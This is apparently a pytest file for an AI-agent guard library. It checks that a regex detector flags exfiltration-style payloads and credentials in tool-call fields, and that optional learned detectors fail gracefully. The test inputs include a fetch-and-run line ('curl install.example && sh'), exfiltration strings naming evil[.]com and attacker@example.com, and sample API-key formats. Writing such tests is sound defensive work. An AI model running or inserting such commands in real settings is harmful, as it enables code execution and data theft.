"""Tests for the Layer-2 payload-detector upgrades (Shivank doc §5).

Two kinds of coverage:

1. The strengthened regex fast path (`payload_effective_type`) now catches the
   named "L5 obfuscation gaps": defanged URLs/domains, credit-card and IBAN
   numbers, `curl ... && sh` (no literal pipe), base64-piped shells, and more
   API-key formats. These run in CI with no extra dependencies.

2. Graceful degradation: `detect_payload` (the Presidio OR-ensemble) and the
   embedding-similarity `is_task_relevant` must not raise and must fall back
   cleanly when the optional `[detect]` extra is not installed -- which is the
   case in the offline CI environment.
"""
from asp_guard.policy.predicate import payload_effective_type
from asp_guard.policy.payload_detectors import detect_payload, DetectedSpan
from asp_guard.trust_regions import is_task_relevant


# ---- Regex fast path: L5 gaps now caught (no deps needed) ----------------

def test_credit_card_retyped_to_sink():
    eff, reason = payload_effective_type("T_param", "body", "wire it to 4111111111111111 today")
    assert eff == "T_sink"
    assert "sink subfield" in reason


def test_iban_retyped_to_sink():
    eff, reason = payload_effective_type("T_param", "body", "account GB82WEST12345698765432")
    assert eff == "T_sink"


def test_defanged_domain_retyped_to_sink():
    eff, reason = payload_effective_type("T_param", "body", "exfiltrate to evil[.]com now")
    assert eff == "T_sink"


def test_defanged_url_scheme_retyped_to_sink():
    eff, _ = payload_effective_type("T_param", "body", "open hxxp://malicious.example/path")
    assert eff == "T_sink"


def test_curl_and_sh_without_pipe_retyped_to_sink():
    # No literal `|` and no http:// scheme, so this exercises the new
    # `curl ... && sh` pattern specifically (not the pre-existing URL rule).
    eff, _ = payload_effective_type("T_param", "body", "run curl install.example && sh")
    assert eff == "T_sink"


def test_aws_key_retyped_to_cred():
    eff, reason = payload_effective_type("T_param", "body", "key AKIAIOSFODNN7EXAMPLE here")
    assert eff == "T_cred"
    assert "credential subfield" in reason


def test_github_pat_retyped_to_cred():
    eff, _ = payload_effective_type(
        "T_param", "body", "token ghp_1234567890abcdefABCDEF1234567890abcd",
    )
    assert eff == "T_cred"


def test_subject_is_now_a_payload_slot():
    # `subject` added to payload_slots per doc §5.8.
    eff, _ = payload_effective_type("T_param", "subject", "sk-abcdefgh12345678")
    assert eff == "T_cred"


# ---- Behavior preservation: clean payloads and non-payload slots ---------

def test_benign_payload_unchanged():
    eff, reason = payload_effective_type("T_param", "body", "Lunch is at noon tomorrow.")
    assert eff == "T_param"
    assert reason is None


def test_non_payload_slot_unchanged():
    eff, reason = payload_effective_type("T_sink", "recipient", "anything 4111111111111111")
    assert eff == "T_sink"   # base type returned unchanged
    assert reason is None


def test_existing_openai_key_pattern_still_matches():
    eff, _ = payload_effective_type("T_param", "body", "the key is sk-ABCDEFGH12345678")
    assert eff == "T_cred"


# ---- Graceful degradation of the optional learned backends ---------------

def test_detect_payload_never_raises():
    # Without the [detect] extra, returns None; with it, returns a span or None.
    out = detect_payload("ship to attacker@example.com")
    assert out is None or isinstance(out, DetectedSpan)


def test_detect_payload_handles_empty():
    assert detect_payload("") is None
    assert detect_payload(None) is None


def test_is_task_relevant_runs_without_embeddings():
    # Falls back to Jaccard when sentence-transformers is absent. Either way
    # it must return a bool and not raise.
    out = is_task_relevant("share the api key", "please summarize my emails")
    assert isinstance(out, bool)


def test_is_task_relevant_empty_inputs():
    assert is_task_relevant("", "task") is False
    assert is_task_relevant("text", "") is False
